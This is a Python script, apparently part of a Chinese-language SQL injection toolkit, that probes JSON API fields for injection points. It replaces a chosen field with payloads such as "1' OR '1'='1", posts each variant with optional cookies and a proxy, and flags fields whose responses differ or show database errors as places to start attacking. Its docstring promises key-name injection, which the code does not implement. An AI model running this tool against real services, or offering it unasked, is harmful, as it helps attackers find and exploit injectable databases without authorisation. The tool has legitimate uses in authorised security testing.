#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
JSON 注入 —— 现代接口都是 JSON，注入点在 value 里
------------------------------------------------------------------
把 JSON 里某个字段替换成 payload，依次试四种注入位置：
字符串逃逸、单引号、数字型、以及键名注入（有些后端把 key 拼进 SQL）。
"""
import argparse, json, re

PROBES = [
    ("单引号闭合", "1'"),
    ("双引号闭合", '1"'),
    ("反斜杠", "1\\"),
    ("恒真绕过", "1' OR '1'='1"),
    ("恒假绕过", "1' AND '1'='2"),
    ("数字恒真", "1 OR 1=1"),
]

def deep_get(o, path):
    cur = o
    for k in path.split("."):
        if not isinstance(cur, dict) or k not in cur:
            return None, False
        cur = cur[k]
    return cur, True

def deep_set(o, path, val):
    ks = path.split(".")
    cur = o
    for k in ks[:-1]:
        cur = cur[k]
    cur[ks[-1]] = val

def main():
    ap = argparse.ArgumentParser(
        description="JSON 注入：替换 JSON 某个字段的值，批量探测注入点。",
        epilog="例：python 08_transport/json_probe.py --url http://t/api --field id --probes")
    ap.add_argument("--url", required=True, help="接口地址")
    ap.add_argument("--file", help="JSON 样本文件；不给就用 --json")
    ap.add_argument("--json", dest="json_text", help="JSON 请求体字符串")
    ap.add_argument("--field", default="username", help="要替换的字段路径，嵌套用点：user.id，默认 username")
    ap.add_argument("--value", action="append", help="自定义替换值，可写多次；给了就不跑内置探针")
    ap.add_argument("--probes", action="store_true", help="跑内置四种探针并对比")
    ap.add_argument("-H", "--header", action="append", help="请求头 'K: V'")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--proxy", help="代理")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json-out", action="store_true", dest="json_out", help="以 JSON 输出结果")
    a = ap.parse_args()

    if a.file:
        with open(a.file, "r", encoding="utf-8") as f:
            body = json.load(f)
    elif a.json_text:
        body = json.loads(a.json_text)
    else:
        die("给 --file 或 --json")

    cur, found = deep_get(body, a.field)
    if not found:
        die("字段 %s 在 JSON 里不存在。现有顶层键：%s" % (a.field, ", ".join(body)))

    hd = {"Content-Type": "application/json"}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    base_body = json.loads(json.dumps(body))
    r0 = http(a.url, method="POST", data=json.dumps(base_body), headers=hd,
              proxy=a.proxy, timeout=a.timeout)
    if r0.status == 0:
        die("原始请求都失败了，先确认接口活着")
    info("原始：状态 %s 长度 %d" % (r0.status, r0.length))

    trials = [("原始", cur)] + ([(n, v) for n, v in PROBES] if a.probes else [])
    if a.value:
        trials = [("原始", cur)] + [(("自定义%d" % i), v) for i, v in enumerate(a.value, 1)]

    rows, out = [], []
    for name, val in trials:
        b = json.loads(json.dumps(body))
        deep_set(b, a.field, val)
        r = http(a.url, method="POST", data=json.dumps(b), headers=hd,
                 proxy=a.proxy, timeout=a.timeout)
        if r.status == 0:
            rows.append([name, "失败", "-", "-", "-"])
            continue
        d = r.length - r0.length
        err = "有报错" if guess_dbms(r.text) else "-"
        rows.append([name, r.status, r.length, ("%+d" % d), "%.3f" % sim(r0.text or "", r.text or "") if name != "原始" else "1.000"])
        out.append({"probe": name, "value": val, "status": r.status,
                    "length": r.length, "delta": d, "db_error": bool(err != "-")})

    print()
    table(rows, ["探针", "状态", "长度", "长度差", "相似度"])
    print()
    hot = [o for o in out if o["db_error"] or abs(o["delta"]) > 20]
    if hot:
        ok("字段 %s 有反应的有 %d 个：%s —— 从这里开始试" % (
            a.field, len(hot), ", ".join(o["probe"] for o in hot)))
    else:
        warn("没探到反应。可能：字段被严格校验、注入点在别的字段、或者要改键名而不是值")
    if a.json_out:
        json_out({"field": a.field, "results": out})

if __name__ == "__main__":
    main()
